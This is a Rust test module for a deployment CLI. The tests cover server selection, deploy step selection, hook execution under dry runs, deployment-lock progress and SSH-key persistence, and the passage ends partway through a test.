    fn deploy_result_for_target(target: DeployTarget, project_id: Option<i64>) -> DeployResult {
        DeployResult {
            target,
            message: "ok".to_string(),
            server_ip: None,
            deployment_id: None,
            project_id,
            server_name: None,
        }
    }

    fn server_info(
        id: i32,
        project_id: i32,
        name: Option<&str>,
        srv_ip: Option<&str>,
    ) -> stacker_client::ServerInfo {
        stacker_client::ServerInfo {
            id,
            user_id: "user".to_string(),
            project_id,
            cloud_id: Some(7),
            cloud: Some("htz".to_string()),
            region: Some("fsn1".to_string()),
            zone: None,
            server: Some("cpx22".to_string()),
            os: Some("docker-ce".to_string()),
            disk_type: None,
            srv_ip: srv_ip.map(ToOwned::to_owned),
            ssh_port: Some(22),
            ssh_user: Some("root".to_string()),
            name: name.map(ToOwned::to_owned),
            vault_key_path: None,
            connection_mode: "status_panel".to_string(),
            key_status: "active".to_string(),
        }
    }

    #[test]
    fn backup_key_authorization_runs_only_after_real_cloud_deploy_with_project_id() {
        assert!(should_install_cloud_backup_key(
            &deploy_result_for_target(DeployTarget::Cloud, Some(42)),
            false
        ));
        assert!(!should_install_cloud_backup_key(
            &deploy_result_for_target(DeployTarget::Cloud, Some(42)),
            true
        ));
        assert!(!should_install_cloud_backup_key(
            &deploy_result_for_target(DeployTarget::Local, Some(42)),
            false
        ));
        assert!(!should_install_cloud_backup_key(
            &deploy_result_for_target(DeployTarget::Server, Some(42)),
            false
        ));
        assert!(!should_install_cloud_backup_key(
            &deploy_result_for_target(DeployTarget::Cloud, None),
            false
        ));
    }

    #[test]
    fn choose_server_for_project_prefers_requested_server_name_with_ip() {
        let servers = vec![
            server_info(1, 75, Some("old"), Some("203.0.113.10")),
            server_info(2, 75, Some("coolify-current"), Some("203.0.113.42")),
            server_info(3, 75, Some("coolify-current"), None),
        ];

        let selected = choose_server_for_project(servers, 75, Some("coolify-current"), false)
            .expect("matching server should be selected");

        assert_eq!(selected.id, 2);
        assert_eq!(selected.srv_ip.as_deref(), Some("203.0.113.42"));
    }

    #[test]
    fn choose_server_for_project_ignores_other_projects_and_prefers_ip() {
        let servers = vec![
            server_info(1, 10, Some("wrong-project"), Some("203.0.113.1")),
            server_info(2, 75, Some("pending"), None),
            server_info(3, 75, Some("ready"), Some("203.0.113.42")),
        ];

        let selected = choose_server_for_project(servers, 75, None, false)
            .expect("server with IP should be selected");

        assert_eq!(selected.id, 3);
    }

    #[test]
    fn choose_server_for_project_prefers_newest_on_force_new() {
        let servers = vec![
            server_info(10, 75, Some("old-server"), Some("203.0.113.10")),
            server_info(20, 75, Some("new-server"), None),
        ];

        let selected = choose_server_for_project(servers, 75, None, true)
            .expect("newest server should be selected on force_new");

        assert_eq!(selected.id, 20);
    }

    #[test]
    fn extracts_server_ip_from_deployment_status_message() {
        assert_eq!(
            extract_ipv4_from_text("178.104.222.170: Copy files is done"),
            Some("178.104.222.170".to_string())
        );
        assert_eq!(extract_ipv4_from_text("Deployment still in progress"), None);
        assert_eq!(
            extract_ipv4_from_text("invalid 999.104.222.170: message"),
            None
        );
    }

    #[test]
    fn test_deploy_local_dry_run_generates_files() {
        let dir = setup_local_project(&[
            ("index.html", "<h1>hello</h1>"),
            ("stacker.yml", &minimal_config_yaml()),
        ]);
        let executor = MockExecutor::success();

        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            true,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );
        assert!(result.is_ok());

        // Generated files should exist
        assert!(dir.path().join(".stacker/Dockerfile").exists());
        assert!(dir.path().join(".stacker/docker-compose.yml").exists());
    }

    #[test]
    fn test_deploy_local_preserves_existing_dockerfile() {
        let config = "name: test-app\napp:\n  type: static\n  path: .\n  dockerfile: Dockerfile\n";
        let dir = setup_local_project(&[
            ("index.html", "<h1>hello</h1>"),
            ("Dockerfile", "FROM custom:latest\nCOPY . /custom"),
            ("stacker.yml", config),
        ]);
        let executor = MockExecutor::success();

        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            true,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );
        assert!(result.is_ok());

        // Custom Dockerfile should not be overwritten
        let df = std::fs::read_to_string(dir.path().join("Dockerfile")).unwrap();
        assert!(df.contains("custom:latest"));

        // .stacker/Dockerfile should NOT be generated (app.dockerfile is set)
        assert!(!dir.path().join(".stacker/Dockerfile").exists());
    }

    #[test]
    fn test_deploy_local_uses_existing_compose() {
        let config = "name: test-app\napp:\n  type: static\n  path: .\ndeploy:\n  compose_file: docker-compose.yml\n";
        let dir = setup_local_project(&[
            ("index.html", "<h1>hello</h1>"),
            (
                "docker-compose.yml",
                "version: '3.8'\nservices:\n  web:\n    image: nginx\n",
            ),
            ("stacker.yml", config),
        ]);
        let executor = MockExecutor::success();

        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            true,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );
        assert!(result.is_ok());

        // .stacker/docker-compose.yml should NOT be generated
        assert!(!dir.path().join(".stacker/docker-compose.yml").exists());
    }

    #[test]
    fn test_deploy_creates_missing_dotenv_from_example_for_compose_env_file() {
        let config = "name: test-app\napp:\n  type: static\n  path: .\ndeploy:\n  compose_file: docker-compose.yml\n";
        let dir = setup_local_project(&[
            ("index.html", "<h1>hello</h1>"),
            (
                "docker-compose.yml",
                "services:\n  web:\n    image: nginx\n    env_file: .env\n",
            ),
            (".env.example", "APP_ENV=production\n"),
            ("stacker.yml", config),
        ]);
        let executor = MockExecutor::success();

        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            true,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );

        assert!(result.is_ok());
        let env_path = dir.path().join(".env");
        assert_eq!(
            std::fs::read_to_string(&env_path).unwrap(),
            "APP_ENV=production\n"
        );
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            assert_eq!(
                std::fs::metadata(&env_path).unwrap().permissions().mode() & 0o777,
                0o600
            );
        }
    }

    #[test]
    fn test_deploy_reports_missing_env_file_without_raw_bundle_error() {
        let config = "name: test-app\napp:\n  type: static\n  path: .\ndeploy:\n  compose_file: docker-compose.yml\n";
        let dir = setup_local_project(&[
            (
                "docker-compose.yml",
                "services:\n  web:\n    image: nginx\n    env_file: .env\n",
            ),
            ("stacker.yml", config),
        ]);
        let executor = MockExecutor::success();

        let err = run_deploy(
            dir.path(),
            None,
            Some("local"),
            true,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        )
        .unwrap_err();

        let msg = err.to_string();
        assert!(msg.contains("Missing env file referenced by compose env_file"));
        assert!(msg.contains(".env.example"));
    }

    #[test]
    fn test_deploy_falls_back_when_configured_compose_missing() {
        let config = "name: test-app\napp:\n  type: static\n  path: .\ndeploy:\n  compose_file: stacker/docker-compose.yml\n";
        let dir = setup_local_project(&[
            ("index.html", "<h1>hello</h1>"),
            ("stacker.yml", config),
            (
                ".stacker/docker-compose.yml",
                "services:\n  app:\n    image: nginx\n",
            ),
        ]);
        let executor = MockExecutor::success();

        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            true,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );
        assert!(result.is_ok());
    }

    #[test]
    fn test_deploy_environment_override_uses_environment_compose() {
        let config = r#"
name: device-api
app:
  type: static
  path: .
deploy:
  target: local
"#;
        let compose = r#"
services:
  api:
    image: device-api:latest
    environment:
      RUST_LOG: warning
"#;
        let dir = setup_local_project(&[
            ("index.html", "<h1>hello</h1>"),
            ("stacker.yml", config),
            ("docker/production/compose.yml", compose),
        ]);
        let executor = MockExecutor::success();

        let result = run_deploy_for_environment(
            dir.path(),
            None,
            Some("local"),
            Some("production"),
            true,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );

        assert!(result.is_ok());
        assert!(
            !dir.path().join(".stacker/docker-compose.yml").exists(),
            "environment compose should be used instead of generating .stacker/docker-compose.yml"
        );
    }

    #[test]
    fn test_deploy_local_with_image_skips_build() {
        let config = "name: test-app\napp:\n  type: static\n  path: .\n  image: nginx:latest\n";
        let dir = setup_local_project(&[("stacker.yml", config)]);
        let executor = MockExecutor::success();

        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            true,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );
        assert!(result.is_ok());

        // No Dockerfile should be generated (using image)
        assert!(!dir.path().join(".stacker/Dockerfile").exists());
    }

    #[test]
    fn test_step_selection_only_and_from_semantics() {
        assert!(StepSelection::all().runs(DeployStep::Validate));
        assert!(StepSelection::all().runs(DeployStep::PostDeploy));

        let only = StepSelection::from_cli(Some("generate"), None).unwrap();
        assert!(!only.runs(DeployStep::Validate));
        assert!(only.runs(DeployStep::Generate));
        assert!(!only.runs(DeployStep::PreBuild));
        assert!(!only.runs(DeployStep::Deploy));
        assert!(!only.runs(DeployStep::PostDeploy));

        let from = StepSelection::from_cli(None, Some("deploy")).unwrap();
        assert!(!from.runs(DeployStep::Validate));
        assert!(!from.runs(DeployStep::Generate));
        assert!(!from.runs(DeployStep::PreBuild));
        assert!(from.runs(DeployStep::Deploy));
        assert!(from.runs(DeployStep::PostDeploy));
    }

    #[test]
    fn test_step_selection_rejects_unknown_and_conflicting() {
        let err = StepSelection::from_cli(Some("nope"), None).unwrap_err();
        assert!(
            err.contains("validate") && err.contains("post-deploy"),
            "error should list the valid steps: {err}"
        );
        assert!(StepSelection::from_cli(Some("deploy"), Some("deploy")).is_err());
        // Underscore and mixed-case spellings are accepted.
        assert_eq!(
            DeployStep::parse("pre_build").unwrap(),
            DeployStep::PreBuild
        );
        assert_eq!(
            DeployStep::parse("POST-DEPLOY").unwrap(),
            DeployStep::PostDeploy
        );
    }

    #[test]
    fn test_only_generate_creates_artifacts_without_deploy_or_hooks() {
        let config =
            "name: test-app\napp:\n  type: static\n  path: .\n  image: nginx:latest\nhooks:\n  pre_build: hook.sh\n";
        let dir = setup_local_project(&[
            ("stacker.yml", config),
            ("hook.sh", "#!/bin/sh\necho pre\n"),
        ]);
        let executor = MockExecutor::success();
        let store = FileCredentialStore::new(dir.path().join("credentials.json"));
        let cred_manager = CredentialsManager::new(store);

        let result = run_deploy_with_credentials_manager(
            dir.path(),
            None,
            Some("local"),
            None,
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
            &cred_manager,
            HookPolicy::default(),
            StepSelection::from_cli(Some("generate"), None).unwrap(),
        );
        assert!(result.is_ok());
        // The generate step produced the artifacts ...
        assert!(dir.path().join(".stacker/docker-compose.yml").exists());
        // ... but neither the pre-build hook nor the deploy ran.
        let calls = executor.calls.lock().unwrap().clone();
        assert!(
            !calls.iter().any(|(program, _)| program == "sh"),
            "pre-build hook must not run: {calls:?}"
        );
        assert!(
            !calls.iter().any(|(_, args)| args.iter().any(|a| a == "up")),
            "deploy must not run: {calls:?}"
        );
    }

    #[test]
    fn test_only_pre_build_dry_run_does_not_execute_hook() {
        // 47634: a unique high host port — the port-conflict pre-check probes
        // real sockets, so parallel tests must not share the port.
        let config = "name: test-app\napp:\n  type: static\n  path: .\n  image: nginx:latest\n  ports:\n  - '47634:80'\nhooks:\n  pre_build: hook.sh\n";
        let files = [
            ("stacker.yml", config),
            ("hook.sh", "#!/bin/sh\necho pre\n"),
        ];

        // Positive control: without --dry-run the pre-build hook DOES run, so
        // the dry-run assertion below is meaningful and not vacuous.
        let dir = setup_local_project(&files);
        let executor = MockExecutor::success();
        let store = FileCredentialStore::new(dir.path().join("credentials.json"));
        let cred_manager = CredentialsManager::new(store);
        let result = run_deploy_with_credentials_manager(
            dir.path(),
            None,
            Some("local"),
            None,
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
            &cred_manager,
            HookPolicy::default(),
            StepSelection::from_cli(Some("pre-build"), None).unwrap(),
        );
        assert!(result.is_ok(), "pre-build must succeed: {result:?}");
        let calls = executor.calls.lock().unwrap().clone();
        assert!(
            calls.iter().any(|(program, _)| program == "sh"),
            "pre-build hook must run without --dry-run: {calls:?}"
        );

        // With --dry-run the hook must NOT execute (the hooks-only early-return
        // path used to run it unconditionally).
        let dir = setup_local_project(&files);
        let executor = MockExecutor::success();
        let store = FileCredentialStore::new(dir.path().join("credentials.json"));
        let cred_manager = CredentialsManager::new(store);
        let result = run_deploy_with_credentials_manager(
            dir.path(),
            None,
            Some("local"),
            None,
            true,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
            &cred_manager,
            HookPolicy::default(),
            StepSelection::from_cli(Some("pre-build"), None).unwrap(),
        );
        assert!(result.is_ok(), "dry-run pre-build must succeed: {result:?}");
        let calls = executor.calls.lock().unwrap().clone();
        assert!(
            !calls.iter().any(|(program, _)| program == "sh"),
            "dry-run must not execute the pre-build hook: {calls:?}"
        );
    }

    #[test]
    fn test_only_deploy_reuses_artifacts_and_skips_hooks() {
        // 47631: a unique high host port — the port-conflict pre-check probes
        // real sockets, so parallel tests must not share the port.
        let config = "name: test-app\napp:\n  type: static\n  path: .\n  image: nginx:latest\n  ports:\n  - '47631:80'\nhooks:\n  pre_build: hook.sh\n";
        let dir = setup_local_project(&[
            ("stacker.yml", config),
            ("hook.sh", "#!/bin/sh\necho pre\n"),
        ]);
        let executor = MockExecutor::success();
        let store = FileCredentialStore::new(dir.path().join("credentials.json"));
        let cred_manager = CredentialsManager::new(store);

        // Produce the artifacts first (generate step).
        let gen = run_deploy_with_credentials_manager(
            dir.path(),
            None,
            Some("local"),
            None,
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
            &cred_manager,
            HookPolicy::default(),
            StepSelection::from_cli(Some("generate"), None).unwrap(),
        );
        assert!(gen.is_ok());

        // Deploy-only: artifacts are reused, the pre-build hook is not re-run.
        let result = run_deploy_with_credentials_manager(
            dir.path(),
            None,
            Some("local"),
            None,
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
            &cred_manager,
            HookPolicy::default(),
            StepSelection::from_cli(Some("deploy"), None).unwrap(),
        );
        result.expect("deploy-only run must succeed (artifacts reused)");
        let calls = executor.calls.lock().unwrap().clone();
        assert!(
            !calls.iter().any(|(program, _)| program == "sh"),
            "pre-build hook must not run: {calls:?}"
        );
        assert!(
            calls.iter().any(|(_, args)| args.iter().any(|a| a == "up")),
            "deploy must run: {calls:?}"
        );
    }

    #[test]
    fn test_only_deploy_without_artifacts_errors_with_hint() {
        let config = "name: test-app\napp:\n  type: static\n  path: .\n  image: nginx:latest\n";
        let dir = setup_local_project(&[("stacker.yml", config)]);
        let executor = MockExecutor::success();
        let store = FileCredentialStore::new(dir.path().join("credentials.json"));
        let cred_manager = CredentialsManager::new(store);

        let result = run_deploy_with_credentials_manager(
            dir.path(),
            None,
            Some("local"),
            None,
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
            &cred_manager,
            HookPolicy::default(),
            StepSelection::from_cli(Some("deploy"), None).unwrap(),
        );
        let err = result.expect_err("deploy without artifacts must fail");
        assert!(
            err.to_string().contains("--only generate"),
            "error should point at the generate step: {err}"
        );
    }

    #[test]
    fn test_from_deploy_skips_pre_build_but_runs_deploy_and_post_deploy() {
        // 47632: unique high host port (parallel tests must not share it).
        let config = "name: test-app\napp:\n  type: static\n  path: .\n  image: nginx:latest\n  ports:\n  - '47632:80'\nhooks:\n  pre_build: hook.sh\n  post_deploy: post.sh\n";
        let dir = setup_local_project(&[
            ("stacker.yml", config),
            ("hook.sh", "#!/bin/sh\necho pre\n"),
            ("post.sh", "#!/bin/sh\necho post\n"),
        ]);
        let executor = MockExecutor::success();
        let store = FileCredentialStore::new(dir.path().join("credentials.json"));
        let cred_manager = CredentialsManager::new(store);

        // Artifacts must exist before `--from deploy` (generate is skipped).
        let gen = run_deploy_with_credentials_manager(
            dir.path(),
            None,
            Some("local"),
            None,
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
            &cred_manager,
            HookPolicy::default(),
            StepSelection::from_cli(Some("generate"), None).unwrap(),
        );
        assert!(gen.is_ok());

        let result = run_deploy_with_credentials_manager(
            dir.path(),
            None,
            Some("local"),
            None,
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
            &cred_manager,
            HookPolicy::default(),
            StepSelection::from_cli(None, Some("deploy")).unwrap(),
        );
        result.expect("--from deploy run must succeed");
        let calls = executor.calls.lock().unwrap().clone();
        assert!(
            !calls
                .iter()
                .any(|(_, args)| args.iter().any(|a| a.ends_with("hook.sh"))),
            "pre-build hook must not run: {calls:?}"
        );
        assert!(
            calls.iter().any(|(_, args)| args.iter().any(|a| a == "up")),
            "deploy must run: {calls:?}"
        );
        assert!(
            calls
                .iter()
                .any(|(_, args)| args.iter().any(|a| a.ends_with("post.sh"))),
            "post-deploy hook must run: {calls:?}"
        );
    }

    #[test]
    fn test_only_validate_skips_generation() {
        let config = "name: test-app\napp:\n  type: static\n  path: .\n  image: nginx:latest\n";
        let dir = setup_local_project(&[("stacker.yml", config)]);
        let executor = MockExecutor::success();
        let store = FileCredentialStore::new(dir.path().join("credentials.json"));
        let cred_manager = CredentialsManager::new(store);

        let result = run_deploy_with_credentials_manager(
            dir.path(),
            None,
            Some("local"),
            None,
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
            &cred_manager,
            HookPolicy::default(),
            StepSelection::from_cli(Some("validate"), None).unwrap(),
        );
        assert!(result.is_ok());
        assert!(
            !dir.path().join(".stacker/docker-compose.yml").exists(),
            "validate must not generate artifacts"
        );
    }

    #[test]
    fn test_step_progress_slot_records_completed_step() {
        let config = "name: test-app\napp:\n  type: static\n  path: .\n  image: nginx:latest\n";
        let dir = setup_local_project(&[("stacker.yml", config)]);
        // The slot annotates an existing lock — it never creates one (a
        // placeholder would shadow real locks in target resolution).
        DeploymentLock::for_local().save(dir.path()).unwrap();

        let executor = MockExecutor::success();
        let store = FileCredentialStore::new(dir.path().join("credentials.json"));
        let cred_manager = CredentialsManager::new(store);
        let result = run_deploy_with_credentials_manager(
            dir.path(),
            None,
            Some("local"),
            None,
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
            &cred_manager,
            HookPolicy::default(),
            StepSelection::from_cli(Some("generate"), None).unwrap(),
        );
        assert!(result.is_ok());

        let lock = DeploymentLock::load_for_target(dir.path(), "local")
            .unwrap()
            .expect("lock still present");
        let progress = lock.progress.expect("progress slot recorded");
        assert_eq!(progress.last_completed_step.as_deref(), Some("generate"));
        assert!(!progress.fingerprint.is_empty());
    }

    #[test]
    fn test_step_progress_without_lock_is_a_noop() {
        let config = "name: test-app\napp:\n  type: static\n  path: .\n  image: nginx:latest\n";
        let dir = setup_local_project(&[("stacker.yml", config)]);
        DeploymentLock::record_step_progress(dir.path(), "local", "fp", "generate").unwrap();
        assert!(
            DeploymentLock::load_for_target(dir.path(), "local")
                .unwrap()
                .is_none(),
            "no placeholder lock may be created"
        );
    }

    #[test]
    fn test_step_progress_checkpoint_points_at_failed_step() {
        // 47633: unique high host port (parallel tests must not share it).
        let config = "name: test-app\napp:\n  type: static\n  path: .\n  image: nginx:latest\n  ports:\n  - '47633:80'\n";
        let dir = setup_local_project(&[("stacker.yml", config)]);
        DeploymentLock::for_local().save(dir.path()).unwrap();

        let store = FileCredentialStore::new(dir.path().join("credentials.json"));
        let cred_manager = CredentialsManager::new(store);

        // Artifacts first (records `generate` in the slot).
        let gen = run_deploy_with_credentials_manager(
            dir.path(),
            None,
            Some("local"),
            None,
            false,
            false,
            false,
            &MockExecutor::success(),
            &RemoteDeployOverrides::default(),
            "runc",
            &cred_manager,
            HookPolicy::default(),
            StepSelection::from_cli(Some("generate"), None).unwrap(),
        );
        assert!(gen.is_ok());

        // `--from deploy` with a failing runtime: the deploy step starts (the
        // checkpoint moves one step back) and fails.
        let failing = MockExecutor {
            calls: Mutex::new(Vec::new()),
            output: CommandOutput {
                exit_code: 1,
                stdout: String::new(),
                stderr: "compose failed".to_string(),
            },
        };
        let result = run_deploy_with_credentials_manager(
            dir.path(),
            None,
            Some("local"),
            None,
            false,
            false,
            false,
            &failing,
            &RemoteDeployOverrides::default(),
            "runc",
            &cred_manager,
            HookPolicy::default(),
            StepSelection::from_cli(None, Some("deploy")).unwrap(),
        );
        assert!(result.is_err());

        let lock = DeploymentLock::load_for_target(dir.path(), "local")
            .unwrap()
            .expect("lock still present");
        let progress = lock.progress.expect("progress slot recorded");
        assert_eq!(
            progress.last_completed_step.as_deref(),
            Some("pre-build"),
            "a failed deploy leaves the checkpoint one step back, so the \
             resume hint points at the failed step"
        );
        assert_eq!(
            DeployStep::parse(progress.last_completed_step.as_deref().unwrap())
                .unwrap()
                .next(),
            Some(DeployStep::Deploy),
            "resume hint derives to the failed step"
        );
    }

    #[test]
    fn test_input_fingerprint_tracks_inputs() {
        let config = "name: test-app\napp:\n  type: static\n  path: .\n  image: nginx:latest\nhooks:\n  pre_build: hook.sh\n";
        let dir =
            setup_local_project(&[("stacker.yml", config), ("hook.sh", "#!/bin/sh\necho hi\n")]);
        let config_path = dir.path().join("stacker.yml");
        let cfg = StackerConfig::from_file(&config_path).unwrap();
        let fp1 = crate::cli::deployment_lock::input_fingerprint(&config_path, dir.path(), &cfg);
        let fp1_again =
            crate::cli::deployment_lock::input_fingerprint(&config_path, dir.path(), &cfg);
        assert_eq!(fp1, fp1_again, "same inputs must give the same fingerprint");

        std::fs::write(dir.path().join("hook.sh"), "#!/bin/sh\necho changed\n").unwrap();
        let fp2 = crate::cli::deployment_lock::input_fingerprint(&config_path, dir.path(), &cfg);
        assert_ne!(fp1, fp2, "a changed hook must invalidate the fingerprint");

        std::fs::write(&config_path, config.replace("test-app", "other-app")).unwrap();
        let cfg2 = StackerConfig::from_file(&config_path).unwrap();
        let fp3 = crate::cli::deployment_lock::input_fingerprint(&config_path, dir.path(), &cfg2);
        assert_ne!(
            fp1, fp3,
            "a changed stacker.yml must invalidate the fingerprint"
        );
    }

    #[test]
    fn test_save_deployment_lock_preserves_progress_slot() {
        let config = "name: test-app\napp:\n  type: static\n  path: .\n\
deploy:\n  target: server\n  server:\n    host: 203.0.113.5\n    user: deploy\n    ssh_key: /home/me/.ssh/stacker-project-test\n";
        let dir = setup_local_project(&[("stacker.yml", config)]);

        let cmd = DeployCommand {
            service: None,
            target: Some("server".to_string()),
            environment: None,
            file: None,
            dry_run: false,
            force_rebuild: false,
            project_name: None,
            key_name: None,
            key_id: None,
            server_name: None,
            server_host: None,
            server_user: None,
            server_ssh_key: None,
            watch: None,
            lock: false,
            force_new: false,
            runtime: "runc".to_string(),
            plan: false,
            apply_plan: None,
            no_hooks: false,
            allow_untrusted_hooks: false,
            notify: false,
            only_step: None,
            from_step: None,
        };
        let result = DeployResult {
            target: DeployTarget::Server,
            message: "ok".to_string(),
            server_ip: None,
            deployment_id: None,
            project_id: None,
            server_name: None,
        };

        cmd.save_deployment_lock(dir.path(), &result, false, true)
            .unwrap();
        DeploymentLock::record_step_progress(dir.path(), "server", "fp-1", "generate").unwrap();
        // The final lock save rebuilds the lock from the deploy result — it
        // must not clobber the slot recorded during the run.
        cmd.save_deployment_lock(dir.path(), &result, false, true)
            .unwrap();

        let lock = DeploymentLock::load_for_target(dir.path(), "server")
            .unwrap()
            .expect("lock exists");
        let progress = lock
            .progress
            .expect("progress survives the final lock save");
        assert_eq!(progress.last_completed_step.as_deref(), Some("generate"));
        assert_eq!(progress.fingerprint, "fp-1");
    }

    #[test]
    fn test_deploy_cloud_requires_login() {
        let dir = setup_local_project(&[("stacker.yml", &cloud_config_yaml())]);
        let executor = MockExecutor::success();
        let store = FileCredentialStore::new(dir.path().join("credentials.json"));
        let cred_manager = CredentialsManager::new(store);

        let result = run_deploy_with_credentials_manager(
            dir.path(),
            None,
            None,
            None,
            true,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
            &cred_manager,
            HookPolicy::default(),
            StepSelection::all(),
        );
        assert!(result.is_err());

        let err = format!("{}", result.unwrap_err());
        assert!(
            err.contains("Login required") || err.contains("login"),
            "Expected login error, got: {}",
            err
        );
    }

    #[test]
    fn test_host_is_unresolved_placeholder() {
        assert!(host_is_unresolved_placeholder("${EXISTING_SERVER_HOST}"));
        assert!(host_is_unresolved_placeholder("${BASE_PATH}/host"));
        assert!(!host_is_unresolved_placeholder("203.0.113.10"));
        assert!(!host_is_unresolved_placeholder("my.example.com"));
        assert!(!host_is_unresolved_placeholder(""));
    }

    // Regression test for GH #239: a dual-target stacker.yml with both
    // deploy.server (host: ${EXISTING_SERVER_HOST}) and deploy.cloud
    // previously crashed on the missing env var entirely. After that fix,
    // `deploy.server` is left deliberately unresolved for a cloud deploy —
    // but the pre-existing "auto-switch to server if deploy.server looks
    // private/intranet" check then misclassified the literal `${...}`
    // placeholder as a private host (it contains no '.') and silently
    // switched the target, attempting a nonsense server deploy instead of
    // the requested cloud one.
    #[test]
    fn test_deploy_cloud_with_unresolved_server_placeholder_stays_cloud() {
        let config = "name: test-app\napp:\n  type: static\n  path: .\n\
deploy:\n  target: server\n  server:\n    host: ${EXISTING_SERVER_HOST}\n    user: ${EXISTING_SERVER_USER}\n\
  cloud:\n    provider: hetzner\n    region: eu-central\n    size: cpx11\n";
        let dir = setup_local_project(&[("stacker.yml", config)]);
        let executor = MockExecutor::success();
        let store = FileCredentialStore::new(dir.path().join("credentials.json"));
        let cred_manager = CredentialsManager::new(store);
        cred_manager
            .save(&StoredCredentials {
                access_token: "test-token".to_string(),
                refresh_token: None,
                token_type: "Bearer".to_string(),
                expires_at: chrono::Utc::now() + chrono::Duration::hours(1),
                email: Some("test@example.com".to_string()),
                server_url: Some("https://example.test".to_string()),
                org: None,
                domain: None,
            })
            .unwrap();

        // No EXISTING_SERVER_HOST/EXISTING_SERVER_USER set anywhere. This
        // dry-run still reaches out to the (fake, unreachable) Stacker API
        // to resolve the cloud project, so it's expected to fail here on a
        // network/DNS error — the point of this test is that the failure's
        // `target` stays Cloud, proving the deploy target was never
        // silently switched to Server by the unresolved-placeholder host.
        let result = run_deploy_with_credentials_manager(
            dir.path(),
            None,
            Some("cloud"),
            None,
            true,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
            &cred_manager,
            HookPolicy::default(),
            StepSelection::all(),
        );

        match result {
            Err(CliError::DeployFailed { target, .. })
            | Err(CliError::StackerUnreachable { target, .. }) => {
                assert_eq!(
                    target,
                    DeployTarget::Cloud,
                    "deploy target must not be silently switched to Server because of an \
                     unresolved deploy.server.host placeholder"
                );
            }
            other => panic!(
                "expected a DeployFailed(target: Cloud) error, got: {:?}",
                other
            ),
        }
    }

    // Regression test for GH issue #225: `stacker deploy --target server`
    // (and by extension `stacker target server`, which reuses the same
    // lock) permanently wrote `ssh_key: null` to the deployment lock after
    // a successful deploy, because `DeploymentLock::from_result` always
    // initializes `ssh_key: None` and `save_deployment_lock`'s
    // DeployTarget::Server branch copied server_ip/ssh_user/ssh_port from
    // `stacker.yml`'s resolved `deploy.server` but never copied `ssh_key`.
    // Any later command reading the lock (not stacker.yml) for connection
    // details then failed SSH key auth, regardless of how correctly
    // EXISTING_SERVER_KEY-style env vars were configured.
    #[test]
    fn test_save_deployment_lock_carries_ssh_key_for_server_target() {
        let config = "name: test-app\napp:\n  type: static\n  path: .\n\
deploy:\n  target: server\n  server:\n    host: 203.0.113.5\n    user: deploy\n    ssh_key: /home/me/.ssh/stacker-project-test\n";
        let dir = setup_local_project(&[("stacker.yml", config)]);

        let cmd = DeployCommand {
            service: None,
            target: Some("server".to_string()),
            environment: None,
            file: None,
            dry_run: false,
            force_rebuild: false,
            project_name: None,
            key_name: None,
            key_id: None,
            server_name: None,
            server_host: None,
            server_user: None,
            server_ssh_key: None,
            watch: None,
            lock: false,
            force_new: false,
            runtime: "runc".to_string(),
            plan: false,
            apply_plan: None,
            no_hooks: false,
            allow_untrusted_hooks: false,
            notify: false,
            only_step: None,
            from_step: None,
        };
        let result = DeployResult {
            target: DeployTarget::Server,
            message: "ok".to_string(),
            server_ip: None,
            deployment_id: None,
            project_id: None,
            server_name: None,
        };

        cmd.save_deployment_lock(dir.path(), &result, false, true)
            .unwrap();

        let lock = DeploymentLock::load_for_target(dir.path(), "server")
            .unwrap()
            .expect("server lock should have been written");
        assert_eq!(
            lock.ssh_key,
            Some(PathBuf::from("/home/me/.ssh/stacker-project-test")),
            "ssh_key from stacker.yml's deploy.server must survive into the lock"
        );
        assert_eq!(
            DeploymentLock::read_active_target(dir.path()).unwrap(),
            Some("server".to_string()),
            "successful deploy must claim the active target"
        );
    }

    #[test]
    fn test_save_deployment_lock_skips_active_target_when_failed() {
        let config = "name: test-app\napp:\n  type: static\n  path: .\n\
deploy:\n  target: server\n  server:\n    host: 203.0.113.5\n    user: deploy\n    ssh_key: /home/me/.ssh/stacker-project-test\n";
        let dir = setup_local_project(&[("stacker.yml", config)]);
        DeploymentLock::write_active_target(dir.path(), "local").unwrap();

        let cmd = DeployCommand {
            service: None,
            target: Some("server".to_string()),
            environment: None,
            file: None,
            dry_run: false,
            force_rebuild: false,
            project_name: None,
            key_name: None,
            key_id: None,
            server_name: None,
            server_host: None,
            server_user: None,
            server_ssh_key: None,
            watch: None,
            lock: false,
            force_new: false,
            runtime: "runc".to_string(),
            plan: false,
            apply_plan: None,
            no_hooks: false,
            allow_untrusted_hooks: false,
            notify: false,
            only_step: None,
            from_step: None,
        };
        let result = DeployResult {
            target: DeployTarget::Server,
            message: "ok".to_string(),
            server_ip: None,
            deployment_id: None,
            project_id: None,
            server_name: None,
        };

